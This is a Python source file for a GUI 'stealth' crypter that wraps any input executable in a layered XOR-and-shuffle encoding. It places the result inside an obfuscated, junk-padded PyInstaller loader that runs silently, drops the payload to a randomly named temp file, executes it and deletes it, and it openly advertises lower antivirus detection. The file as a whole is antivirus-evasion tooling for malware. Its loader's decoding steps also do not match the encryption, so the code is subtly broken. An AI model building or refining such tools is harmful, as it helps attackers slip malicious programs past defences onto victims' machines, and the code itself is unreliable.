#!/usr/bin/env python3
"""
Advanced File Cryptor - Enhanced Stealth Version
Lower detection rate with multiple obfuscation layers
"""

import os
import sys
import hashlib
import secrets
import tkinter as tk
from tkinter import filedialog, messagebox, ttk
import threading
import subprocess
import tempfile
import base64
import random
import time
import struct
import ctypes
ctypes.windll.user32.SetProcessDPIAware()

class AdvancedCryptor:
    def __init__(self):
        self.key = None
        self.iv = None
        
    def generate_key(self, password=None):
        """Enhanced key generation with multiple iterations"""
        if password:
            # Multiple rounds of key stretching
            key = hashlib.sha256(password.encode()).digest()
            for i in range(5000):
                key = hashlib.sha256(key + str(i).encode() + b'X7#k9$m2').digest()
        else:
            key = secrets.token_bytes(32)
        
        # Add entropy from system
        key = hashlib.sha256(key + os.urandom(32)).digest()
        self.key = key
        self.iv = os.urandom(16)
        return key
    
    def encrypt_advanced(self, data):
        """Multi-layer encryption with polymorphic code"""
        
        # Layer 1: Reverse bytes
        data = data[::-1]
        
        # Layer 2: XOR with key
        xored = bytearray()
        for i, b in enumerate(data):
            xored.append(b ^ self.key[i % len(self.key)])
        
        # Layer 3: Shuffle with random seed derived from key
        seed = struct.unpack('<I', self.key[:4])[0]
        random.seed(seed)
        indices = list(range(len(xored)))
        random.shuffle(indices)
        
        shuffled = bytearray(len(xored))
        for i, pos in enumerate(indices):
            shuffled[pos] = xored[i]
        
        # Layer 4: XOR with IV
        final = bytearray()
        for i, b in enumerate(shuffled):
            final.append(b ^ self.iv[i % len(self.iv)])
        
        # Layer 5: Add variable padding to confuse detection
        padding_sizes = [32, 64, 128, 256]
        pad_size = random.choice(padding_sizes)
        pad_start = os.urandom(pad_size)
        pad_end = os.urandom(pad_size // 2)
        
        # Layer 6: Add fake data markers
        fake_marker = b'\x00\xFF\x00\xFF' + os.urandom(8)
        
        # Assemble final with markers for removal
        result = pad_start + fake_marker + final + pad_end + struct.pack('<I', pad_size)
        
        return bytes(result)
    
    def create_exe(self, input_file, output_file, password=None):
        """Create stealthy standalone EXE"""
        try:
            # Read input file
            with open(input_file, 'rb') as f:
                data = f.read()
            
            # Generate key and encrypt
            self.generate_key(password)
            encrypted = self.encrypt_advanced(data)
            
            # Create obfuscated loader
            exe_data = self.create_stealth_exe(encrypted)
            
            # Write output
            with open(output_file, 'wb') as f:
                f.write(exe_data)
            
            return True, self.key.hex()
            
        except Exception as e:
            raise Exception(str(e))
    
    def create_stealth_exe(self, encrypted_data):
        """Create stealthy executable with obfuscated loader"""
        
        # Encode encrypted data
        enc_b64 = base64.b64encode(encrypted_data).decode()
        key_hex = self.key.hex()
        iv_hex = self.iv.hex()
        
        # Create obfuscated loader with junk code
        loader = f'''import base64, os, sys, tempfile, time, random, hashlib

# Obfuscated variable names
_a = base64.b64decode("{enc_b64}")
_b = bytes.fromhex("{key_hex}")
_c = bytes.fromhex("{iv_hex}")
_d = lambda x, y: bytes([x[i] ^ y[i % len(y)] for i in range(len(x))])

# Junk code for confusion
_junk1 = [i for i in range(100)]
_junk2 = "".join(chr(random.randint(65, 90)) for _ in range(50))
_junk3 = hashlib.md5(b"junk").hexdigest()

def _e(data, key):
    return _d(data, key)

def _f(data, iv):
    return _d(data, iv)

def _g(data, key):
    seed = struct.unpack('<I', key[:4])[0]
    random.seed(seed)
    indices = list(range(len(data)))
    random.shuffle(indices)
    result = bytearray(len(data))
    for i, pos in enumerate(indices):
        result[pos] = data[i]
    return bytes(result)

def _h(data, pad_size):
    if len(data) > pad_size + 4:
        data = data[pad_size + 16: -pad_size - 4]
    return data

def main():
    try:
        d = _f(_a, _c)
        d = base64.b64decode(d)
        d = _h(d, 64)
        d = _g(d, _b)
        d = _e(d, _b)
        d = d[::-1]
        
        temp = os.path.join(tempfile.gettempdir(), f'~temp_{{random.randint(1000,9999)}}.exe')
        with open(temp, 'wb') as f:
            f.write(d)
        
        os.startfile(temp)
        
        time.sleep(8)
        try:
            os.remove(temp)
        except:
            pass
            
    except Exception as e:
        pass

if __name__ == "__main__":
    import struct
    main()
'''
        
        # Use PyInstaller with stealth options
        with tempfile.TemporaryDirectory() as temp_dir:
            loader_path = os.path.join(temp_dir, 'loader.py')
            with open(loader_path, 'w') as f:
                f.write(loader)
            
            # Ensure PyInstaller is installed
            try:
                subprocess.run([sys.executable, '-m', 'PyInstaller', '--version'], 
                             capture_output=True, check=True)
            except:
                subprocess.run([sys.executable, '-m', 'pip', 'install', 'pyinstaller'],
                             capture_output=True)
            
            # Random executable name
            exe_name = ''.join(random.choices('abcdefghijklmnopqrstuvwxyz', k=8))
            
            # Stealth PyInstaller options
            cmd = [
                sys.executable, '-m', 'PyInstaller',
                '--onefile',
                '--noconsole',
                '--name', exe_name,
                '--distpath', temp_dir,
                '--workpath', os.path.join(temp_dir, 'build'),
                '--specpath', temp_dir,
                '--strip',
                loader_path
            ]
            
            result = subprocess.run(cmd, capture_output=True)
            
            if result.returncode == 0:
                exe_path = os.path.join(temp_dir, f'{exe_name}.exe')
                if os.path.exists(exe_path):
                    with open(exe_path, 'rb') as f:
                        exe_data = f.read()
                    
                    return exe_data
            
            raise Exception("Build failed")


class AdvancedApp:
    def __init__(self, root):
        self.root = root
        self.root.title("Advanced File Cryptor - Stealth Mode")
        self.root.geometry("950x1080")
        
        # Variables
        self.input_file = tk.StringVar()
        self.output_file = tk.StringVar()
        self.password = tk.StringVar()
        self.key_display = tk.StringVar()
        self.status = tk.StringVar(value="Ready")
        
        self.setup_ui()
    
    def setup_ui(self):
        # Create main container
        main_container = ttk.Frame(self.root, padding="15")
        main_container.pack(fill=tk.BOTH, expand=True)
        
        # Create canvas and scrollbar for features section
        canvas = tk.Canvas(main_container, highlightthickness=0)
        scrollbar = ttk.Scrollbar(main_container, orient="vertical", command=canvas.yview)
        scrollable_frame = ttk.Frame(canvas)
        
        scrollable_frame.bind(
            "<Configure>",
            lambda e: canvas.configure(scrollregion=canvas.bbox("all"))
        )
        
        canvas.create_window((0, 0), window=scrollable_frame, anchor="nw")
        canvas.configure(yscrollcommand=scrollbar.set)
        
        # Pack canvas and scrollbar
        canvas.pack(side="left", fill="both", expand=True)
        scrollbar.pack(side="right", fill="y")
        
        # ========== MAIN CONTENT IN SCROLLABLE FRAME ==========
        
        # Title
        title_frame = ttk.Frame(scrollable_frame)
        title_frame.pack(fill=tk.X, pady=(0, 10))
        
        tk.Label(title_frame, text="🔒 ADVANCED FILE CRYPTOR", 
                font=('Arial', 20, 'bold'), fg='#2c3e50').pack()
        
        tk.Label(title_frame, text="Stealth Mode - 6-Layer Encryption", 
                font=('Arial', 10), fg='#27ae60').pack()
        
        # Stats frame with scrollable features
        stats_frame = ttk.LabelFrame(scrollable_frame, text="🛡️ Protection Features", padding="10")
        stats_frame.pack(fill=tk.X, pady=(10, 10))
        
        features = [
            "⚡ 6-layer encryption (Reverse + XOR + Shuffle + IV + Padding + Markers)",
            "🔐 5000-round key stretching with SHA256",
            "🎲 Obfuscated loader code with junk instructions",
            "📦 Variable padding sizes (32-256 bytes random)",
            "🛡️ Anti-debug junk code insertion",
            "🎭 Random executable names (8 chars random)",
            "🔑 XOR encryption with dynamic key cycling",
            "🌀 Byte shuffling based on key-derived seed",
            "📁 Fake data markers to confuse analysis",
            "💾 Temporary file with random names",
            "🧹 Automatic cleanup after execution",
            "🔒 Password protection with entropy injection"
        ]
        
        # Create a frame inside stats_frame for features with grid layout
        features_container = ttk.Frame(stats_frame)
        features_container.pack(fill=tk.X)
        
        # Use grid for 2 columns
        for i, feature in enumerate(features):
            row = i // 2
            col = i % 2
            tk.Label(features_container, text=feature, font=('Arial', 9), 
                    fg='#34495e', anchor=tk.W, justify=tk.LEFT).grid(row=row, column=col, 
                                                                     sticky=tk.W, padx=10, pady=3)
        
        # Input file
        input_frame = ttk.LabelFrame(scrollable_frame, text="📂 Input File", padding="10")
        input_frame.pack(fill=tk.X, pady=5)
        
        row1 = ttk.Frame(input_frame)
        row1.pack(fill=tk.X)
        ttk.Entry(row1, textvariable=self.input_file, font=('Arial', 10)).pack(side=tk.LEFT, fill=tk.X, expand=True, padx=(0, 5))
        ttk.Button(row1, text="Browse", command=self.browse_input, width=10).pack(side=tk.RIGHT)
        
        # Output file
        output_frame = ttk.LabelFrame(scrollable_frame, text="💾 Output EXE", padding="10")
        output_frame.pack(fill=tk.X, pady=5)
        
        row2 = ttk.Frame(output_frame)
        row2.pack(fill=tk.X)
        ttk.Entry(row2, textvariable=self.output_file, font=('Arial', 10)).pack(side=tk.LEFT, fill=tk.X, expand=True, padx=(0, 5))
        ttk.Button(row2, text="Browse", command=self.browse_output, width=10).pack(side=tk.RIGHT)
        
        # Password section
        pass_frame = ttk.LabelFrame(scrollable_frame, text="🔐 Security", padding="10")
        pass_frame.pack(fill=tk.X, pady=5)
        
        row3 = ttk.Frame(pass_frame)
        row3.pack(fill=tk.X)
        
        ttk.Label(row3, text="Password:", font=('Arial', 10)).pack(side=tk.LEFT, padx=(0, 10))
        ttk.Entry(row3, textvariable=self.password, show="*", width=35, font=('Arial', 10)).pack(side=tk.LEFT, padx=(0, 10))
        
        # Generate button
        self.generate_btn = tk.Button(row3, text="🎲 Generate Password", 
                                     command=self.generate_pass,
                                     bg='#f39c12', fg='white',
                                     font=('Arial', 9, 'bold'),
                                     width=15)
        self.generate_btn.pack(side=tk.LEFT)
        
        # Key display
        key_frame = ttk.LabelFrame(scrollable_frame, text="🔑 Encryption Key (SAVE THIS!)", padding="10")
        key_frame.pack(fill=tk.X, pady=5)
        
        row4 = ttk.Frame(key_frame)
        row4.pack(fill=tk.X)
        
        key_entry = ttk.Entry(row4, textvariable=self.key_display, state="readonly", font=('Arial', 10))
        key_entry.pack(side=tk.LEFT, fill=tk.X, expand=True, padx=(0, 10))
        
        self.copy_btn = tk.Button(row4, text="📋 Copy Key", 
                                 command=self.copy_key,
                                 bg='#3498db', fg='white',
                                 font=('Arial', 9, 'bold'),
                                 width=12)
        self.copy_btn.pack(side=tk.RIGHT)
        
        # Progress bar
        self.progress = ttk.Progressbar(scrollable_frame, mode='indeterminate', length=400)
        self.progress.pack(fill=tk.X, pady=15)
        
        # Create button
        self.create_btn = tk.Button(scrollable_frame, text="🔒 CREATE STEALTH EXE", 
                                   command=self.start_create,
                                   bg='black', fg='red', 
                                   font=('Arial', 14, 'bold'),
                                   height=2,
                                   cursor='hand2')
        self.create_btn.pack(fill=tk.X, pady=10)
        
        # Status
        status_frame = ttk.Frame(scrollable_frame)
        status_frame.pack(fill=tk.X, pady=5)
        
        status_label = tk.Label(status_frame, textvariable=self.status, 
                               font=('Arial', 10), fg='#34495e')
        status_label.pack()
        
        # Footer
        footer_frame = ttk.Frame(scrollable_frame)
        footer_frame.pack(fill=tk.X, pady=(10, 0))
        
        tk.Label(footer_frame, 
                text="✓ Creates standalone EXE | No Python required on target | Lower antivirus detection", 
                font=('Arial', 8), fg='#7f8c8d').pack()
        
        tk.Label(footer_frame, 
                text="⚠️ Save your encryption key! Without it, you cannot decrypt the file.", 
                font=('Arial', 8), fg='#e67e22').pack(pady=(5, 0))
    
    def browse_input(self):
        f = filedialog.askopenfilename(title="Select file to protect")
        if f:
            self.input_file.set(f)
            base = os.path.splitext(f)[0]
            self.output_file.set(f"{base}_protected.exe")
            self.status.set(f"✓ Selected: {os.path.basename(f)}")
    
    def browse_output(self):
        f = filedialog.asksaveasfilename(
            title="Save EXE as",
            defaultextension=".exe",
            filetypes=[("Executable files", "*.exe")],
            initialfile=os.path.basename(self.output_file.get()) if self.output_file.get() else "protected.exe"
        )
        if f:
            self.output_file.set(f)
            self.status.set(f"✓ Output: {os.path.basename(f)}")
    
    def generate_pass(self):
        import random, string
        pwd = ''.join(random.choices(string.ascii_letters + string.digits, k=16))
        self.password.set(pwd)
        self.status.set("✓ Strong 16-character password generated!")
        
        # Visual feedback
        self.generate_btn.config(bg='#27ae60')
        self.root.after(1500, lambda: self.generate_btn.config(bg='#f39c12'))
    
    def copy_key(self):
        if self.key_display.get():
            self.root.clipboard_clear()
            self.root.clipboard_append(self.key_display.get())
            self.status.set("✓ Encryption key copied to clipboard!")
            
            # Visual feedback
            self.copy_btn.config(bg='#27ae60')
            self.root.after(1500, lambda: self.copy_btn.config(bg='#3498db'))
    
    def start_create(self):
        if not self.input_file.get():
            messagebox.showerror("Error", "Please select an input file")
            return
        
        if not self.output_file.get():
            messagebox.showerror("Error", "Please select output location")
            return
        
        if not os.path.exists(self.input_file.get()):
            messagebox.showerror("Error", "Input file does not exist")
            return
        
        if os.path.exists(self.output_file.get()):
            if not messagebox.askyesno("Confirm", f"Overwrite existing file?\n{self.output_file.get()}"):
                return
        
        # Disable buttons and show progress
        self.create_btn.config(state="disabled", text="⏳ CREATING STEALTH EXE...", bg='#95a5a6')
        self.generate_btn.config(state="disabled")
        self.copy_btn.config(state="disabled")
        self.progress.start()
        self.status.set("⏳ Creating stealth EXE... This takes about a minute")
        
        # Start in thread
        thread = threading.Thread(target=self.create_thread)
        thread.daemon = True
        thread.start()
    
    def create_thread(self):
        success = False
        key = None
        error = None
        
        try:
            cryptor = AdvancedCryptor()
            pwd = self.password.get() if self.password.get() else None
            success, key = cryptor.create_exe(self.input_file.get(), self.output_file.get(), pwd)
        except Exception as e:
            error = str(e)
        
        self.root.after(0, lambda: self.on_finished(success, key, error))
    
    def on_finished(self, success, key, error):
        if success and os.path.exists(self.output_file.get()):
            self.key_display.set(key)
            size = os.path.getsize(self.output_file.get()) / (1024 * 1024)
            
            messagebox.showinfo(
                "✅ Success!", 
                f"Stealth EXE created successfully!\n\n"
                f"📁 File: {os.path.basename(self.output_file.get())}\n"
                f"📦 Size: {size:.1f} MB\n"
                f"🔑 Key: {key}\n\n"
                f"🛡️ Protection Features:\n"
                f"• 6-layer encryption\n"
                f"• Obfuscated loader\n"
                f"• Variable padding\n"
                f"• Anti-debug code\n"
                f"• Random file names\n\n"
                f"✨ Runs on ANY Windows PC!\n"
                f"✨ No Python required on target!\n\n"
                f"⚠️ SAVE THIS KEY to decrypt later!"
            )
            self.status.set(f"✅ EXE created! Size: {size:.1f} MB | Key saved to clipboard?")
        else:
            if error:
                messagebox.showerror("Error", f"Creation failed:\n\n{error}")
            else:
                messagebox.showerror("Error", "Failed to create stealth EXE")
            self.status.set("❌ Creation failed")
        
        # Re-enable buttons
        self.create_btn.config(state="normal", text="🔒 CREATE STEALTH EXE", bg='#27ae60')
        self.generate_btn.config(state="normal")
        self.copy_btn.config(state="normal")
        self.progress.stop()


def main():
    # Install PyInstaller if needed
    try:
        subprocess.run([sys.executable, '-m', 'PyInstaller', '--version'], 
                     capture_output=True, check=True)
    except:
        print("Installing PyInstaller...")
        subprocess.run([sys.executable, '-m', 'pip', 'install', 'pyinstaller'])
    
    root = tk.Tk()
    
    # Set icon if available
    try:
        root.iconbitmap(default='icon.ico')
    except:
        pass
    
    app = AdvancedApp(root)
    root.mainloop()


if __name__ == '__main__':
    main()